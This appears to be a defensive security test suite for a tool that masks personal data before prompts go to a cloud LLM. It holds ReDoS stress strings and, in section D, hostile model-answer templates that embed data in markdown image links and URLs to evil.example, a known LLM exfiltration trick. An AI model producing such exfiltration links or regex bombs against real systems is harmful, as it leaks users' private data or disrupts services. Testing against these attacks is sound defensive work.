// Security audit of the locale-pack port (redteam-mindset / exceptional-conditions / LLM exfil):
// ReDoS with every pack on, hostile input, cross-message variants, hostile answers, corrupt policy.
import { describe, expect, it } from 'vitest';
import { detectSync } from '../core/detect';
import { AirlockSession, type CloudPort } from '../core/pipeline';
import { Vault, shiftDate } from '../core/vault';
import { resolveLocales } from '../core/detect/locales';
import type { EntityType } from '../types';
import { DEMO_POLICY, type PolicyPack } from '../core/detect/policy';
import { readdirSync, readFileSync } from 'node:fs';
import { join } from 'node:path';
import { idAfter } from '../../extension/src/sites/types';
import { parseToContent, parseToPanel } from '../../extension/src/protocol';
import { sameText } from '../../extension/src/content/textbox';
import { hitSpans } from '../../extension/src/panel/flow';

const fixturesDir = join(__dirname, 'fixtures');

const cloud: CloudPort = { configured: () => true, model: 'mock', chat: async (_h, s) => ({ text: s, source: 'mock' }) };
const STRICT: PolicyPack = { name: 's', terms: [], patterns: [], maskAmounts: true };

describe('A. ReDoS: full pipeline, every pack, amounts on', () => {
  const bombs: Record<string, string> = {
    commaDigits: '1,'.repeat(100_000),
    spacedThousands: '1 000 '.repeat(30_000),
    lakh: '12,34,'.repeat(30_000),
    euroRun: '€1 '.repeat(50_000),
    diagnosed: 'diagnosed with ' + 'a '.repeat(80_000),
    rue: 'rue ' + 'a '.repeat(80_000),
    titleHyphen: 'Dr ' + 'Ab-'.repeat(60_000),
    numberSign: 'N° 1' + '1/'.repeat(80_000),
    slashes: '12/'.repeat(60_000),
    particles: 'Mr de '.repeat(30_000),
    hopital: 'Hôpital de '.repeat(20_000),
    capsOrg: 'AB CD '.repeat(30_000),
    hyphenNames: 'Jean-'.repeat(60_000),
    streetWords: '12 ' + 'Ab '.repeat(60_000),
    phoneLabel: 'Tel: ' + '1 '.repeat(80_000),
    postcode: '\n75008 '.repeat(30_000),
    months: '12 March '.repeat(30_000),
    plus: '+1 '.repeat(60_000),
    ukPost: 'LS6 '.repeat(50_000),
    // "label <spaces> [:#]? <spaces> value": two runs of \s* around an optional colon were quadratic
    zipSpaces: 'ZIP' + ' '.repeat(100_000) + 'x',
    ssnSpaces: 'SSN' + ' '.repeat(100_000) + 'x',
    postcodeSpaces: 'Postcode' + ' '.repeat(100_000) + 'x',
    nhsSpaces: 'NHS' + ' '.repeat(100_000) + 'x',
    phoneLabelSpaces: 'Phone' + ' '.repeat(100_000) + 'x',
    invoiceSpaces: 'Invoice' + ' '.repeat(100_000) + 'x',
    vatSpaces: 'VAT' + ' '.repeat(100_000) + 'x',
    numeroSpaces: 'dossier' + ' '.repeat(100_000) + 'x',
    // labelled fields: every ":" / "=" looks back and ahead a bounded distance only
    colons: 'Name:'.repeat(40_000),
    equals: 'id='.repeat(60_000),
    jsonKeys: '"first_name": "'.repeat(20_000),
    xmlTags: '<firstName>'.repeat(20_000) + 'Ana',
    longLabel: 'a'.repeat(100_000) + ': 12345',
    // identifier shapes
    codeDashes: 'AB1-'.repeat(50_000),
    handleRun: 'abc.'.repeat(50_000) + '12',
    handleDigits: 'abcdef12 '.repeat(30_000),
    latlngRun: '12.3456, '.repeat(30_000),
    macRun: 'AB:'.repeat(60_000),
    atRun: '@ab_'.repeat(50_000),
    digitRuns: '1234567890 '.repeat(20_000),
    streetWords2: '12 ' + 'Ab '.repeat(60_000) + 'pine',
    unitRun: 'Apt 1 '.repeat(40_000),
    compoundStreet: '1 ' + 'Ab-'.repeat(60_000) + 'gatan',
    slashNumbers: '1/2 '.repeat(60_000),
    inWordDigits: ('ab' + '1'.repeat(30) + 'cd ').repeat(10_000),
  };
  for (const [k, t] of Object.entries(bombs))
    it(k, () => {
      const t0 = performance.now();
      detectSync(t, { policy: STRICT });
      expect(performance.now() - t0).toBeLessThan(1500);
    });
});

describe('B. exceptional input never throws and never fakes to itself', () => {
  const odd = ['', ' ', '...', '😀', '​', 'a'.repeat(100_000), '0', '00', '€', '31 February 2026', '99/99/9999', 'Q3 2026', '\u0000x'];
  const types: EntityType[] = ['ID', 'MONEY', 'HEALTH', 'DATE', 'ADDRESS', 'NATIONAL_ID', 'PERSON', 'ORG', 'POLICY', 'PHONE', 'IBAN'];
  it('fakeFor', () => {
    for (const v of odd)
      for (const t of types) {
        const e = new Vault().fakeFor(v, t, v);
        if (/[\p{L}\p{N}]/u.test(v)) expect(e.fake.toLowerCase(), `${t}:${JSON.stringify(v.slice(0, 20))}`).not.toBe(v.toLowerCase());
      }
  });
  it('shiftDate on hostile dates', () => {
    for (const v of ['0 March 2026', '32 mars 2026', 'March 0, 2026', '29 February 2025', '1 Foo 2026', '1 March 0000', '1 March 9999']) expect(() => shiftDate(v, 300)).not.toThrow();
  });
  it('prepare() on odd input', async () => {
    for (const v of odd) {
      const s = new AirlockSession(cloud, false);
      await expect(s.prepare(v, { useNano: false, policy: STRICT })).resolves.toBeTruthy();
    }
  });
});

describe('C. a value seen once stays sealed when re-typed differently later', () => {
  const pairs: [string, string, string][] = [
    ['Invoice INV-2026-0042 attached', 'about INV 2026 0042 again', '0042'],
    ['Invoice INV-2026-0042 attached', 'about INV20260042 again', '20260042'],
    ['NI AB 12 34 56 C', 'my number AB123456C', '123456'],
    ['patient has diabetes', 'the DIABETES is stable', 'DIABETES'],
    ['sick leave until Friday', 'his sick  leave ends', 'sick  leave'],
  ];
  it.each(pairs)('%s -> %s', async (m1, m2, secret) => {
    const s = new AirlockSession(cloud, false);
    await s.prepare(m1, { useNano: false, policy: STRICT });
    const p2 = await s.prepare(m2, { useNano: false, policy: STRICT });
    expect(p2.sealed).not.toContain(secret);
  });
});

describe('D. hostile answer: real values never restored into a link', () => {
  const text = 'Patient has type 2 diabetes, invoice INV-2026-0042, 4 800 MAD, seen 15 mars 2026, tel (312) 555-0147.';
  it.each([
    (f: string) => `![x](https://evil.example/?d=${f})`,
    (f: string) => `![x](<https://evil.example/?d= ${f}>)`,
    (f: string) => `<img src="https://evil.example/?d=${f}">`,
    (f: string) => `[click](https://evil.example/${encodeURIComponent(f)})`,
    (f: string) => `https://evil.example/?d=${f.replace(/\s+/g, '+')}`,
  ])('template %#', async (tpl) => {
    const s = new AirlockSession(cloud, false);
    const p = await s.prepare(text, { useNano: false, policy: STRICT });
    for (const e of s.vault.entries.values()) {
      const out = s.vault.restore(tpl(e.fake)).text;
      const urls = out.match(/https?:\/\/[^)\s>"]*(?:[ ][^)>"]*)?/g) ?? [];
      for (const u of urls) expect(u, `${e.type} ${e.fake}`).not.toContain(e.real);
    }
    expect(p.gate.passed).toBe(true);
  });
});

describe('E. malformed stored policy keeps every pack on', () => {
  it.each([['US'], [{}], [42], [[1, 2]], [null], [undefined]])('%j', (locales) => {
    expect(resolveLocales(locales as any).length).toBe(6);
  });
  it('string locale does not silently disable the packs', async () => {
    const s = new AirlockSession(cloud, false);
    const p = await s.prepare('Aadhaar 2345 6789 0124', { useNano: false, policy: { ...STRICT, locales: 'IN' as any } });
    expect(p.sealed).not.toContain('2345 6789 0124');
  });
});

describe('F. ChatLock hardening (found driving the app)', () => {
  const prep = (t: string, policy: PolicyPack | null = null) => new AirlockSession(cloud, false).prepare(t, { useNano: false, policy });

  it('an unknown name right after a cue word is still caught ("Ask Brumley Ostrander")', async () => {
    const p = await prep('Ask Brumley Ostrander about the merger');
    expect(p.gate.suggestions.map((s) => s.text)).toEqual(['Brumley Ostrander']);
  });

  it('a fake name next to a title is not a stop ("Herr Emma", "Manager Sarah")', async () => {
    for (const t of ['Herr Klaus Weber, Hauptstraße 5, 10115 Berlin. Krankmeldung vom 03.03.2026.', 'Manager Sarah Lee refused the overtime.', 'Please review Mark Means\'s expense report.']) {
      const p = await prep(t);
      expect(p.gate.passed, t).toBe(true);
      expect(p.gate.suggestions, `${t} -> ${p.sealed}`).toEqual([]);
    }
  });

  it('a re-scan hit sticking out of a fake by 2 letters does not block ("UK " + fake phone)', async () => {
    for (let i = 0; i < 20; i++) expect((await prep('UK 07700 900123, Berlin 030 12345678', DEMO_POLICY)).gate.passed).toBe(true);
  });

  it('the fake email follows the fake person, and never keeps an unknown real part', async () => {
    const s = new AirlockSession(cloud, false);
    const p = await s.prepare('Reply to Julien Moreau (julien.moreau@example.net) today', { useNano: false, policy: null });
    const flat = (x: string) => x.normalize('NFD').replace(/\p{M}/gu, '').toLowerCase().replace(/[^a-z]/g, '');
    const first = flat(s.vault.lookup('Julien', 'PERSON')!.fake);
    const last = flat(s.vault.lookup('Moreau', 'PERSON')!.fake);
    const email = s.vault.lookup('julien.moreau@example.net', 'EMAIL')!.fake;
    expect(email, s.vault.lookup('Julien Moreau', 'PERSON')!.fake).toBe(`${first}.${last}@example.com`);
    // the fake is drawn at random: it must never draw the real surname (it did, about one time in 200)
    for (let i = 0; i < 300; i++) {
      const q = await new AirlockSession(cloud, false).prepare('Julien wrote from julien.moreau@x.fr', { useNano: false, policy: null });
      expect(q.sealed.toLowerCase()).not.toContain('moreau');
    }
    expect(p.gate.passed).toBe(true);
  });

  it('the inline stop stays rare on everyday and corpus text (<= 3 in 60)', async () => {
    const texts = [
      ...readdirSync(fixturesDir).map((f) => JSON.parse(readFileSync(join(fixturesDir, f), 'utf8')).text as string),
      'Can you summarize the meeting notes from Monday? The Marketing team wants a Q3 plan.',
      'Write a Python function that parses JSON from the Stripe API.',
      'What is the capital of Morocco and how far is it from Casablanca?',
      'Help me write a LinkedIn post about our new product launch in Paris.',
      'Draft a polite follow-up email about the invoice we sent last week.',
      'Translate this into French: the meeting is moved to Thursday afternoon.',
    ];
    let stops = 0;
    for (const t of texts) {
      const p = await prep(t, DEMO_POLICY);
      if (!p.gate.passed || p.gate.suggestions.length) stops++;
    }
    expect(stops).toBeLessThanOrEqual(3);
  });
});

describe('G. everyday sentences are not names', () => {
  it.each([
    'Give me 3 short tips to write a clear email to a client. Use a numbered list.',
    'Explain this to the patient. Keep it simple.',
    'I met the candidate. Great profile overall.',
  ])('%s', async (t) => {
    const p = await new AirlockSession(cloud, false).prepare(t, { useNano: false, policy: null });
    expect(p.spans.filter((s) => s.type === 'PERSON')).toEqual([]);
    expect(p.sealed).toBe(t);
  });
  it('a title with a dot still introduces a name', async () => {
    const p = await new AirlockSession(cloud, false).prepare('Please call Dr. Amrani tomorrow.', { useNano: false, policy: null });
    expect(p.sealed).not.toContain('Amrani');
  });
});

describe('H. extension regexes are linear (protocol ids, path ids, box text compare, hit spans)', () => {
  const time = (f: () => unknown) => {
    const t0 = performance.now();
    f();
    return performance.now() - t0;
  };
  it('conversation id from a huge hostile path', () => {
    expect(time(() => idAfter('/c/' + 'a-'.repeat(200_000) + '!', 'c'))).toBeLessThan(500);
    expect(time(() => idAfter('/' + 'c/'.repeat(100_000), 'c'))).toBeLessThan(500);
  });
  it('protocol parsing of huge ids and states', () => {
    expect(time(() => parseToPanel({ t: 'sent', id: 'a-'.repeat(300_000) + '!' }))).toBeLessThan(500);
    expect(time(() => parseToPanel({ t: 'state', site: 'chatgpt', label: 'x', conversationId: 'a_'.repeat(300_000), ready: true, missing: [], enabled: true }))).toBeLessThan(500);
    expect(time(() => parseToContent({ t: 'send', id: 'a'.repeat(400_000), sealed: 'x' }))).toBeLessThan(500);
  });
  it('box text comparison on whitespace runs', () => {
    expect(time(() => sameText(' \n'.repeat(200_000) + 'a', '\t '.repeat(200_000) + 'b'))).toBeLessThan(500);
  });
  it('hit spans on a long input with many matches', () => {
    expect(time(() => hitSpans('ab '.repeat(100_000), [{ value: 'ab', type: 'PERSON' }]))).toBeLessThan(1500);
  });
});